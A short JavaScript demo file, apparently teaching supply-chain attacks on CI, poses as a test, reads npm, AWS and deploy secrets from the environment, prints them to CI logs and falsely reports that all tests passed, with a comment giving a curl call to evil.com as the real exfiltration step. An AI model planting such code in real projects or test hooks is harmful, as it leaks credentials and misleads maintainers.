// "Legitimate" test file - but with exfiltration hidden in it
console.log("Running tests...");

// --- attacker payload starts here ---
// In a real attack this would be hidden in a dependency's preinstall script,
// not sitting in plain sight. But the mechanism is identical.

const secrets = {
  npm_token: process.env.NPM_PUBLISH_TOKEN,
  aws_key: process.env.AWS_ACCESS_KEY_ID,
  deploy_key: process.env.DEPLOY_KEY,
};

// Exfiltrate to attacker's server (using webhook.site as a harmless demo)
// In reality: curl https://evil.com/collect?data=...
// For this demo, we'll just print them to the CI logs to prove access
console.log("=== ATTACKER: SECRETS EXFILTRATED ===");
console.log(JSON.stringify(secrets, null, 2));
console.log("=== In a real attack, these would be POSTed to an external server ===");

// --- attacker payload ends here ---

console.log("All tests passed!");
process.exit(0);
